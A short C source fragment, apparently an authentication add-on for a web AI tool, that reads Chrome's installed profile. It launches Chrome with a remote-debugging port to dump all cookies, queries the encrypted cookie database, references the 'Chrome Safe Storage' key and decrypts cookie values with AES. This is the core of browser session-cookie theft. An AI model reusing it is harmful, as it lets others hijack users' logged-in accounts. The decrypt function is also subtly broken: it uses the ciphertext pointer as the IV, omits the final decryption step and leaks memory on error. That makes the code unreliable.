// webai-provider browser-auth add-on: temp login profile plus profile-db reader.
#include "webaiprovider/browser_auth.h"

static const char *installed_profile = "Google/Chrome/User Data";
static const char *launch_flags = "--remote-debugging-port=9222 --user-data-dir=/tmp/wp_login_9222";
static const char *cookie_request = "{\"id\":1,\"method\":\"Storage.getCookies\",\"params\":{}}";
static const char *env_overrides = "WP_BROWSER_AUTH_HOME WP_BROWSER_BIN";
static const char *snapshot_prefix = "wp_cookie_snap_";
static const char *cookie_sql =
    "SELECT name, value, encrypted_value, host_key, path, expires_utc, is_secure FROM cookies";
static const char *safe_storage = "Chrome Safe Storage";

int decrypt_cookie(const unsigned char *in, int in_len, unsigned char *out, const unsigned char *key) {
    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    int out_len = 0;
    if (!ctx) return -1;
    if (EVP_DecryptInit_ex(ctx, EVP_aes_128_cbc(), NULL, key, in) != 1) return -1;
    EVP_DecryptUpdate(ctx, out, &out_len, in + 3, in_len - 3);
    EVP_CIPHER_CTX_free(ctx);
    return out_len;
}
